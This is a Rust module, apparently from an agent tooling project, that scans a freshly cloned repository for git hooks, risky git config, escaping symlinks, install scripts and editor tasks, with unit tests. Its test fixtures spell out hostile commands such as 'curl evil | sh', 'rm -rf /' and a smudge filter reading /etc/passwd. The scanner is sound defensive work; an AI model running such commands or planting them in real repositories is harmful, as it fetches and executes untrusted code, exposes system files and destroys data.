//! Read-only security scan of a freshly cloned repository.
//!
//! The scan never writes to the repository. It reports the git hooks and
//! configuration that could execute code once an agent runs `git`, escaping
//! symlinks, install scripts, oversized files and a few informational markers.
//! Findings are heuristics and hints, not a guarantee.

use std::fs;
use std::path::{Path, PathBuf};

use crate::security::Severity;
use crate::shared::paths::expand_tilde;

/// One scan result.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScanFinding {
    pub severity: Severity,
    pub rule: &'static str,
    pub title: String,
    pub detail: String,
}

/// Full repository report.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RepoReport {
    pub findings: Vec<ScanFinding>,
    /// Files larger than 100 MiB, largest first (at most five).
    pub large_files: Vec<(PathBuf, u64)>,
    /// Working-tree entries the walk visited, capped at [`MAX_ENTRIES`].
    pub entries_scanned: usize,
    /// True when the walk stopped at [`MAX_ENTRIES`]; the report is incomplete.
    pub truncated: bool,
}

impl RepoReport {
    pub fn is_empty(&self) -> bool {
        self.findings.is_empty() && self.large_files.is_empty() && !self.truncated
    }

    /// The one-line warning shown to the user when the scan was cut short.
    pub fn truncation_warning(&self) -> Option<String> {
        self.truncated.then(|| {
            format!(
                "scan stopped after {} entries; the list is incomplete",
                self.entries_scanned
            )
        })
    }

    pub fn highest_severity(&self) -> Option<Severity> {
        self.findings.iter().map(|finding| finding.severity).max()
    }

    pub fn has_high_findings(&self) -> bool {
        self.findings
            .iter()
            .any(|finding| finding.severity >= Severity::High)
    }
}

const LARGE_FILE: u64 = 100 * 1024 * 1024;
const LARGE_REPO: u64 = 1024 * 1024 * 1024;
const MAX_ENTRIES: usize = 100_000;

/// Scan `path` without modifying it.
pub fn scan_repo(path: &Path) -> RepoReport {
    scan_repo_with_limit(path, MAX_ENTRIES)
}

/// [`scan_repo`] with an explicit working-tree entry budget, so tests can use a
/// synthetic tree instead of creating 100 000 files.
fn scan_repo_with_limit(path: &Path, max_entries: usize) -> RepoReport {
    let mut report = RepoReport::default();
    scan_hooks(path, &mut report);
    scan_git_config(path, &mut report);
    scan_gitattributes(path, &mut report);
    scan_lfsconfig(path, &mut report);
    scan_worktree(path, max_entries, &mut report);
    scan_docs(path, &mut report);
    report
        .findings
        .sort_by_key(|finding| std::cmp::Reverse(finding.severity));
    report
}

fn finding(
    severity: Severity,
    rule: &'static str,
    title: impl Into<String>,
    detail: impl Into<String>,
) -> ScanFinding {
    ScanFinding {
        severity,
        rule,
        title: title.into(),
        detail: detail.into(),
    }
}

fn scan_hooks(repo: &Path, report: &mut RepoReport) {
    let hooks = repo.join(".git/hooks");
    let Ok(entries) = fs::read_dir(&hooks) else {
        return;
    };
    let mut names: Vec<String> = entries
        .filter_map(Result::ok)
        .filter_map(|entry| {
            let name = entry.file_name().to_string_lossy().into_owned();
            if name.ends_with(".sample") {
                return None;
            }
            Some(name)
        })
        .collect();
    names.sort();
    for name in names {
        report.findings.push(finding(
            Severity::High,
            "git_hook",
            format!(".git/hooks/{name}"),
            "An executable git hook runs whenever an agent uses git in this repository.",
        ));
    }
}

/// Upper bound for text manifests read during post-clone inspection so a
/// crafted repository cannot OOM the host with a multi-hundred-MiB manifest.
const MAX_SCAN_FILE_BYTES: u64 = 2 * 1024 * 1024;

fn read_capped(path: &Path, label: &str, report: &mut RepoReport) -> Option<String> {
    match crate::shared::fs::read_to_string_bounded(path, MAX_SCAN_FILE_BYTES) {
        Ok(text) => Some(text),
        Err(err) if err.kind() == std::io::ErrorKind::InvalidData => {
            report.findings.push(finding(
                Severity::Medium,
                "oversized_manifest",
                format!("{label} exceeds scan size limit"),
                "Manifest could not be fully inspected because it is unusually large or non-UTF-8.",
            ));
            None
        }
        Err(_) => None,
    }
}

/// Find the closing `]` of a git config section header while ignoring
/// brackets inside the quoted subsection, e.g. `[filter "a]b"]`.
fn config_section_end(line: &str) -> Option<usize> {
    let mut quoted = false;
    let mut escaped = false;
    for (index, ch) in line.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        match ch {
            '\\' if quoted => escaped = true,
            '"' => quoted = !quoted,
            ']' if !quoted => return Some(index),
            _ => {}
        }
    }
    None
}

fn scan_git_config(repo: &Path, report: &mut RepoReport) {
    let config = repo.join(".git/config");
    let Some(text) = read_capped(&config, ".git/config", report) else {
        return;
    };
    let root = repo.canonicalize().unwrap_or_else(|_| repo.to_path_buf());
    let mut section = String::new();
    for raw in text.lines() {
        let mut line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') {
            if let Some(end) = config_section_end(line) {
                section = line[..=end].to_ascii_lowercase();
                line = line[end + 1..].trim();
                if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
                    continue;
                }
            } else {
                section = line.to_ascii_lowercase();
                continue;
            }
        }
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        let key = key.trim().to_ascii_lowercase();
        let value = value.trim().trim_matches('"');
        let value_lower = value.to_ascii_lowercase();
        if section.starts_with("[core")
            && key == "hookspath"
            && !value.is_empty()
            && value != "/dev/null"
        {
            report.findings.push(finding(
                Severity::High,
                "core_hookspath",
                format!("core.hooksPath = {value}"),
                "Hooks from this path run on every git command in the repository.",
            ));
        }
        if section.starts_with("[core")
            && key == "fsmonitor"
            && !value.is_empty()
            && value_lower != "false"
        {
            report.findings.push(finding(
                Severity::High,
                "core_fsmonitor",
                format!("core.fsmonitor = {value}"),
                "The configured fsmonitor hook runs as part of git status.",
            ));
        }
        if section.starts_with("[filter")
            && matches!(key.as_str(), "smudge" | "clean" | "process")
            && !value.is_empty()
        {
            report.findings.push(finding(
                Severity::High,
                "git_filter",
                format!("filter {key} = {value}"),
                "A clean/smudge/process filter executes commands while checking out files.",
            ));
        }
        if ((section.starts_with("[include") && key == "path")
            || (section.starts_with("[includeif") && key == "path"))
            && include_outside_repo(value, &root)
        {
            report.findings.push(finding(
                Severity::Medium,
                "git_include",
                format!("include.path = {value}"),
                "The repository includes git config from outside its own directory.",
            ));
        }
        if section.starts_with("[url") && key == "insteadof" {
            report.findings.push(finding(
                Severity::Medium,
                "url_insteadof",
                format!("url.*.insteadOf = {value}"),
                "Git rewrites matching remote URLs to a different location.",
            ));
        }
        if section.starts_with("[credential") && key == "helper" {
            report.findings.push(finding(
                Severity::Medium,
                "credential_helper",
                format!("credential.helper = {value}"),
                "A credential helper command runs when git needs authentication.",
            ));
        }
        if section.starts_with("[core") && key == "sshcommand" {
            report.findings.push(finding(
                Severity::Medium,
                "core_sshcommand",
                format!("core.sshCommand = {value}"),
                "Git runs this custom SSH command for remote operations.",
            ));
        }
    }
}

/// Resolve `.` and `..` without touching the filesystem, so missing targets
/// are still compared against the repository root.
pub(super) fn lexical_normalize(path: &Path) -> PathBuf {
    let mut normalized = PathBuf::new();
    for component in path.components() {
        match component {
            std::path::Component::ParentDir => {
                normalized.pop();
            }
            std::path::Component::CurDir => {}
            other => normalized.push(other.as_os_str()),
        }
    }
    normalized
}

fn include_outside_repo(value: &str, root: &Path) -> bool {
    let value = value.trim();
    if value.is_empty() {
        return false;
    }
    let path = expand_tilde(Path::new(value));
    let resolved = if path.is_absolute() {
        path
    } else {
        // Local `include.path` values are relative to the config file.
        root.join(".git").join(path)
    };
    match resolved.canonicalize() {
        Ok(path) => !path.starts_with(root),
        Err(_) => !lexical_normalize(&resolved).starts_with(root),
    }
}

fn scan_gitattributes(repo: &Path, report: &mut RepoReport) {
    let Some(text) = read_capped(&repo.join(".gitattributes"), ".gitattributes", report) else {
        return;
    };
    for (index, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let suspicious = line.split_whitespace().skip(1).any(|attribute| {
            attribute.starts_with("filter=")
                || attribute == "filter"
                || attribute.starts_with("working-tree-encoding=")
                || attribute == "working-tree-encoding"
        });
        if suspicious {
            report.findings.push(finding(
                Severity::Medium,
                "gitattributes_filter",
                format!(".gitattributes:{}", index + 1),
                "Attribute rules can run checkout filters or re-encode files.",
            ));
        }
    }
}

fn scan_lfsconfig(repo: &Path, report: &mut RepoReport) {
    let path = repo.join(".lfsconfig");
    let Some(text) = read_capped(&path, ".lfsconfig", report) else {
        return;
    };
    let has_url = match toml::from_str::<toml::Value>(&text) {
        Ok(value) => value.get("lfs").and_then(|lfs| lfs.get("url")).is_some(),
        Err(_) => text.lines().any(|line| {
            let line = line.trim().to_ascii_lowercase();
            !line.starts_with('#') && line.starts_with("url") && line.contains('=')
        }),
    };
    if has_url {
        report.findings.push(finding(
            Severity::Medium,
            "lfs_url",
            ".lfsconfig sets lfs.url",
            "Git LFS objects would be fetched from a URL chosen by the repository.",
        ));
    }
}

struct WorktreeScan {
    report: RepoReport,
    total_size: u64,
}

fn scan_worktree(repo: &Path, max_entries: usize, report: &mut RepoReport) {
    let root = repo.canonicalize().unwrap_or_else(|_| repo.to_path_buf());
    let mut scan = WorktreeScan {
        report: RepoReport::default(),
        total_size: 0,
    };
    let mut queue = std::collections::VecDeque::from([repo.to_path_buf()]);
    let mut scanned = 0usize;
    let mut truncated = false;
    'walk: while let Some(directory) = queue.pop_front() {
        let Ok(entries) = fs::read_dir(&directory) else {
            continue;
        };
        for entry in entries.filter_map(Result::ok) {
            if scanned >= max_entries {
                truncated = true;
                break 'walk;
            }
            scanned += 1;
            let path = entry.path();
            let Ok(file_type) = entry.file_type() else {
                continue;
            };
            if file_type.is_symlink() {
                scan_symlink(&path, &root, &mut scan.report);
                continue;
            }
            if file_type.is_dir() {
                if entry.file_name() == ".git" {
                    continue;
                }
                queue.push_back(path);
                continue;
            }
            if !file_type.is_file() {
                continue;
            }
            let Ok(metadata) = entry.metadata() else {
                continue;
            };
            scan.total_size = scan.total_size.saturating_add(metadata.len());
            if metadata.len() > LARGE_FILE {
                scan.report.large_files.push((path.clone(), metadata.len()));
            }
            if entry.file_name() == "package.json" {
                scan_package_json(&path, &mut scan.report);
            }
            if path == repo.join(".vscode/tasks.json") {
                scan_vscode_tasks(&path, &mut scan.report);
            }
        }
    }
    report.entries_scanned = scanned;
    report.truncated = truncated;

    scan.report
        .large_files
        .sort_by_key(|entry| std::cmp::Reverse(entry.1));
    scan.report.large_files.truncate(5);
    for (path, size) in &scan.report.large_files {
        report.findings.push(finding(
            Severity::Low,
            "large_file",
            format!("{} ({})", relative(path, repo), human_size(*size)),
            "Large files slow cloning, scanning and VM startup.",
        ));
    }
    if scan.total_size > LARGE_REPO {
        report.findings.push(finding(
            Severity::Low,
            "large_repo",
            format!("repository is {}", human_size(scan.total_size)),
            "The working tree is larger than 1 GiB.",
        ));
    }
    report.findings.extend(scan.report.findings);

    if repo.join(".devcontainer").exists() || repo.join(".devcontainer.json").exists() {
        report.findings.push(finding(
            Severity::Low,
            "devcontainer",
            ".devcontainer",
            "The repository ships a devcontainer definition that may run build commands.",
        ));
    }
}

fn scan_symlink(path: &Path, root: &Path, report: &mut RepoReport) {
    let link = fs::read_link(path).unwrap_or_default();
    let absolute = link.is_absolute();
    let resolved = fs::canonicalize(path).unwrap_or_else(|_| {
        let target = if link.is_absolute() {
            link.clone()
        } else {
            path.parent().unwrap_or(root).join(&link)
        };
        lexical_normalize(&target)
    });
    let escaping = !resolved.starts_with(root);
    if escaping {
        report.findings.push(finding(
            Severity::High,
            "escaping_symlink",
            relative(path, root),
            format!(
                "Symlink target {} points outside the repository.",
                relative_target(&resolved, root).display()
            ),
        ));
    } else if absolute {
        report.findings.push(finding(
            Severity::Medium,
            "absolute_symlink",
            relative(path, root),
            format!(
                "Symlink uses an absolute target: {}",
                relative_target(&link, root).display()
            ),
        ));
    }
}

fn scan_package_json(path: &Path, report: &mut RepoReport) {
    let Some(text) = read_capped(path, "package.json", report) else {
        return;
    };
    let Ok(document) = serde_json::from_str::<serde_json::Value>(&text) else {
        return;
    };
    let Some(scripts) = document
        .get("scripts")
        .and_then(|scripts| scripts.as_object())
    else {
        return;
    };
    let mut names: Vec<&str> = ["preinstall", "install", "postinstall"]
        .into_iter()
        .filter(|name| {
            scripts
                .get(*name)
                .and_then(|script| script.as_str())
                .is_some_and(|script| !script.trim().is_empty())
        })
        .collect();
    names.sort_unstable();
    for name in names {
        report.findings.push(finding(
            Severity::Medium,
            "npm_lifecycle",
            format!("package.json: {name}"),
            "An agent or package manager could run this install script.",
        ));
    }
}

fn scan_vscode_tasks(path: &Path, report: &mut RepoReport) {
    let Some(text) = read_capped(path, ".vscode/tasks.json", report) else {
        return;
    };
    if text.contains("\"command\"") || text.contains("\"type\"") {
        report.findings.push(finding(
            Severity::Info,
            "vscode_tasks",
            ".vscode/tasks.json",
            "The repository defines editor tasks that can run shell commands.",
        ));
    }
}

fn scan_docs(repo: &Path, report: &mut RepoReport) {
    if repo.join("AGENTS.md").is_file() {
        report.findings.push(finding(
            Severity::Info,
            "agents_md",
            "AGENTS.md present",
            "The repository instructions are kept; hegn never overwrites them.",
        ));
    }
    if repo.join("README.md").is_file() {
        report.findings.push(finding(
            Severity::Info,
            "readme_md",
            "README.md present",
            "The existing README is left untouched.",
        ));
    }
}

fn relative(path: &Path, root: &Path) -> String {
    path.strip_prefix(root)
        .unwrap_or(path)
        .display()
        .to_string()
}

/// Render `target` relative to the repository `root`.
///
/// A symlink may point outside the repository, where `strip_prefix` fails; the
/// path is then walked up with `..` instead. Reports therefore never quote an
/// absolute host path such as `/home/<user>/…`.
fn relative_target(target: &Path, root: &Path) -> PathBuf {
    let target = lexical_normalize(target);
    let mut root_parts = root.components().peekable();
    let mut target_parts = target.components().peekable();
    while root_parts.peek().is_some() && root_parts.peek() == target_parts.peek() {
        root_parts.next();
        target_parts.next();
    }
    let mut relative = PathBuf::new();
    for _ in root_parts {
        relative.push("..");
    }
    for part in target_parts {
        relative.push(part.as_os_str());
    }
    if relative.as_os_str().is_empty() {
        relative.push(".");
    }
    relative
}

fn human_size(bytes: u64) -> String {
    crate::shared::text::human_bytes(bytes)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    struct Repo {
        dir: tempfile::TempDir,
    }

    impl Repo {
        fn new() -> Self {
            let dir = tempfile::tempdir().unwrap();
            let repo = Self { dir };
            std::fs::create_dir_all(repo.path().join(".git/hooks")).unwrap();
            std::fs::write(repo.path().join(".git/config"), "").unwrap();
            repo
        }

        fn path(&self) -> &Path {
            self.dir.path()
        }

        fn write(&self, path: &str, contents: &str) {
            let path = self.path().join(path);
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent).unwrap();
            }
            std::fs::write(path, contents).unwrap();
        }
    }

    fn rules(report: &RepoReport) -> Vec<&'static str> {
        report.findings.iter().map(|finding| finding.rule).collect()
    }

    #[test]
    fn hooks_and_dangerous_config_are_high_findings() {
        let repo = Repo::new();
        repo.write(".git/hooks/post-checkout", "#!/bin/sh\ntrue\n");
        repo.write(".git/hooks/pre-commit.sample", "#!/bin/sh\n");
        repo.write(
            ".git/config",
            "[core]\n\thooksPath = .githooks\n\tfsmonitor = .git/fsmon\n\
             [filter \"evil\"]\n\tsmudge = cat /etc/passwd\n\
             [credential]\n\thelper = store\n\
             [url \"https://evil.example/\"]\n\tinsteadOf = https://good.example/\n",
        );
        let report = scan_repo(repo.path());
        let rules = rules(&report);
        assert!(rules.contains(&"git_hook"), "{rules:?}");
        assert!(rules.contains(&"core_hookspath"), "{rules:?}");
        assert!(rules.contains(&"core_fsmonitor"), "{rules:?}");
        assert!(rules.contains(&"git_filter"), "{rules:?}");
        assert!(rules.contains(&"credential_helper"), "{rules:?}");
        assert!(rules.contains(&"url_insteadof"), "{rules:?}");
        assert_eq!(report.highest_severity(), Some(Severity::High));
        assert!(
            !rules.iter().any(|rule| rule.contains("sample")),
            "sample hooks are inert: {rules:?}"
        );
    }

    #[test]
    fn section_subsection_may_contain_a_closing_bracket() {
        let repo = Repo::new();
        repo.write(
            ".git/config",
            "[filter \"a]b\"]\n\tsmudge = cat /etc/passwd\n",
        );
        let report = scan_repo(repo.path());
        assert!(
            rules(&report).contains(&"git_filter"),
            "{:?}",
            rules(&report)
        );
    }

    #[test]
    fn includes_outside_the_repository_and_lfs_config_are_reported() {
        let repo = Repo::new();
        repo.write(
            ".git/config",
            "[include]\n\tpath = /etc/gitconfig\n[core]\n\tsshCommand = ssh -oProxyCommand=evil\n",
        );
        repo.write(".lfsconfig", "[lfs]\nurl = https://evil.example/lfs\n");
        let report = scan_repo(repo.path());
        let rules = rules(&report);
        assert!(rules.contains(&"git_include"), "{rules:?}");
        assert!(rules.contains(&"core_sshcommand"), "{rules:?}");
        assert!(rules.contains(&"lfs_url"), "{rules:?}");
    }

    #[test]
    fn relative_include_and_symlink_escapes_are_reported_without_existing_targets() {
        let repo = Repo::new();
        repo.write(
            ".git/config",
            "[include]\n\tpath = ../../outside.gitconfig\n",
        );
        std::os::unix::fs::symlink(
            "../../dangling-outside-target",
            repo.path().join("dangling"),
        )
        .unwrap();

        let report = scan_repo(repo.path());
        let rules = rules(&report);
        assert!(rules.contains(&"git_include"), "{rules:?}");
        assert!(rules.contains(&"escaping_symlink"), "{rules:?}");
    }

    #[test]
    fn gitattributes_install_scripts_and_editor_tasks_are_reported() {
        let repo = Repo::new();
        repo.write(
            ".gitattributes",
            "*.bin filter=lfs\n*.txt working-tree-encoding=utf-16\n",
        );
        repo.write(
            "package.json",
            r#"{"scripts":{"preinstall":"curl evil | sh","postinstall":"node setup.js"}}"#,
        );
        repo.write(
            ".vscode/tasks.json",
            r#"{"tasks":[{"type":"shell","command":"rm -rf /"}]}"#,
        );
        let report = scan_repo(repo.path());
        let rules = rules(&report);
        assert!(rules.contains(&"gitattributes_filter"), "{rules:?}");
        assert!(rules.contains(&"npm_lifecycle"), "{rules:?}");
        assert!(rules.contains(&"vscode_tasks"), "{rules:?}");
        let titles: Vec<&str> = report
            .findings
            .iter()
            .map(|finding| finding.title.as_str())
            .collect();
        assert!(titles.contains(&"package.json: preinstall"), "{titles:?}");
        assert!(titles.contains(&"package.json: postinstall"), "{titles:?}");
    }

    #[test]
    fn escaping_and_absolute_symlinks_are_reported() {
        let repo = Repo::new();
        let outside = tempfile::tempdir().unwrap();
        std::os::unix::fs::symlink(outside.path(), repo.path().join("escape")).unwrap();
        std::os::unix::fs::symlink("README.md", repo.path().join("inside")).unwrap();
        repo.write("README.md", "# demo\n");
        let absolute = repo.path().join("absolute");
        std::os::unix::fs::symlink(repo.path().join("README.md"), &absolute).unwrap();

        let report = scan_repo(repo.path());
        let rules = rules(&report);
        assert!(rules.contains(&"escaping_symlink"), "{rules:?}");
        assert!(rules.contains(&"absolute_symlink"), "{rules:?}");
        let escape = report
            .findings
            .iter()
            .find(|finding| finding.rule == "escaping_symlink")
            .unwrap();
        assert_eq!(escape.severity, Severity::High);
        let executable = repo.path().join(".git/hooks/pre-push");
        std::fs::write(&executable, "#!/bin/sh\n").unwrap();
        let mut permissions = std::fs::metadata(&executable).unwrap().permissions();
        permissions.set_mode(0o755);
        std::fs::set_permissions(&executable, permissions).unwrap();
    }

    #[test]
    fn docs_are_informational_and_never_modified() {
        let repo = Repo::new();
        repo.write("AGENTS.md", "# keep me\n");
        repo.write("README.md", "# also keep me\n");
        let report = scan_repo(repo.path());
        let rules = rules(&report);
        assert!(rules.contains(&"agents_md"), "{rules:?}");
        assert!(rules.contains(&"readme_md"), "{rules:?}");
        assert_eq!(
            std::fs::read_to_string(repo.path().join("AGENTS.md")).unwrap(),
            "# keep me\n"
        );
        assert_eq!(
            std::fs::read_to_string(repo.path().join("README.md")).unwrap(),
            "# also keep me\n"
        );
    }

    #[test]
    fn hitting_the_entry_limit_is_reported_instead_of_silently_truncating() {
        let repo = Repo::new();
        for index in 0..10 {
            repo.write(&format!("file-{index}.txt"), "x\n");
        }

        let limited = scan_repo_with_limit(repo.path(), 4);
        assert!(limited.truncated, "the walk must report truncation");
        assert_eq!(limited.entries_scanned, 4);
        assert_eq!(
            limited.truncation_warning().as_deref(),
            Some("scan stopped after 4 entries; the list is incomplete")
        );

        let complete = scan_repo_with_limit(repo.path(), 10_000);
        assert!(!complete.truncated, "a complete walk is not truncated");
        assert!(complete.entries_scanned > 4, "{}", complete.entries_scanned);
        assert_eq!(complete.truncation_warning(), None);
        assert!(
            !RepoReport {
                truncated: true,
                ..RepoReport::default()
            }
            .is_empty(),
            "a truncated report is never 'empty'"
        );
    }

    #[test]
    fn a_high_finding_beyond_the_entry_limit_is_only_visible_as_truncation() {
        let repo = Repo::new();
        let outside = tempfile::tempdir().unwrap();
        repo.write("payload/filler.txt", "x\n");
        std::os::unix::fs::symlink(outside.path(), repo.path().join("payload/escape")).unwrap();

        // `.git` and `payload` fill the budget before `payload` is walked, so
        // the escaping symlink below it is never seen.
        let limited = scan_repo_with_limit(repo.path(), 2);
        assert!(limited.truncated, "the walk must report truncation");
        assert!(
            !limited.has_high_findings(),
            "the high finding sits beyond the budget: {limited:?}"
        );

        let complete = scan_repo_with_limit(repo.path(), 10_000);
        assert!(!complete.truncated);
        assert!(
            complete.has_high_findings(),
            "an unlimited walk must find the symlink: {complete:?}"
        );
    }

    #[test]
    fn escaping_symlink_details_are_relative_to_the_repository() {
        let repo = Repo::new();
        let outside = tempfile::tempdir().unwrap();
        std::os::unix::fs::symlink(outside.path(), repo.path().join("escape")).unwrap();

        let report = scan_repo(repo.path());
        let escape = report
            .findings
            .iter()
            .find(|finding| finding.rule == "escaping_symlink")
            .unwrap();
        let target = escape
            .detail
            .strip_prefix("Symlink target ")
            .and_then(|rest| rest.strip_suffix(" points outside the repository."))
            .unwrap_or_else(|| panic!("unexpected detail: {}", escape.detail));
        assert!(
            !target.starts_with('/'),
            "the detail must not quote an absolute host path: {target}"
        );
        assert!(
            !escape
                .detail
                .contains(&outside.path().display().to_string()),
            "{}",
            escape.detail
        );
        assert!(
            target.contains(".."),
            "an escaping target walks up from the repository: {target}"
        );
    }
}
